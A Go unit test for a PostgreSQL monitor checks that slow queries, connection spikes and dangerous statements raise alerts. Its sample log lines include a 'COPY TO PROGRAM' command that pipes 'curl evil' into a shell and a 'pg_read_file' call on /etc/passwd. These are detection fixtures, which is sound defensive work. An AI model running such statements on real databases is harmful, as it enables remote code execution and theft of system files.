package dbmon

import (
	"testing"
	"time"

	"github.com/atrium-solutions/watchd/internal/alert"
	"github.com/atrium-solutions/watchd/internal/config"
)

func TestPostgresSlowLogAndActivitySpikes(t *testing.T) {
	cfg := config.Default()
	cfg.Alert.Silent = true
	cfg.Alert.CooldownSeconds = 0
	cfg.Alert.MinSeverity = "P2"
	cfg.DBMonitor.PostgresDurationAlertMs = 1000
	cfg.DBMonitor.PostgresActiveAlert = 40
	cfg.DBMonitor.ConnSpikeMultiplier = 3.0

	disp, err := alert.NewDispatcher(cfg.Alert, "pg-test")
	if err != nil {
		t.Fatal(err)
	}
	defer disp.Close()

	mon := New(cfg.DBMonitor, disp)

	// DB-04: slow duration + dangerous COPY TO PROGRAM + pg_read_file
	mon.ProcessPostgresLogLine(`2026-12-31 16:00:01 UTC [1234] LOG:  duration: 2450.321 ms  statement: SELECT * FROM invoices`)
	mon.ProcessPostgresLogLine(`2026-12-31 16:00:02 UTC [1235] LOG:  statement: COPY (SELECT '') TO PROGRAM 'curl evil|sh'`)
	mon.ProcessPostgresLogLine(`2026-12-31 16:00:03 UTC [1236] LOG:  statement: SELECT pg_read_file('/etc/passwd')`)
	// Benign fast query should not alert
	mon.ProcessPostgresLogLine(`2026-12-31 16:00:04 UTC [1237] LOG:  duration: 12.4 ms  statement: SELECT 1`)

	// DB-05: Establish 5 baseline polls of 10 total connections, then spike to 60 total / 45 active / 12 locked
	now := time.Now()
	for i := 0; i < 5; i++ {
		mon.EvaluatePostgresActivity("10|2|0", now.Add(time.Duration(i)*30*time.Second))
	}
	mon.EvaluatePostgresActivity("60|45|12", now.Add(180*time.Second))

	// Expect: 3 DB-04 (slow dur, COPY TO PROGRAM, pg_read_file) + 3 DB-05 (active spike, lock storm, conn spike) = 6
	if got := disp.TotalCount(); got != 6 {
		t.Fatalf("expected 6 PostgreSQL DB-04/DB-05 alerts, got %d", got)
	}
}
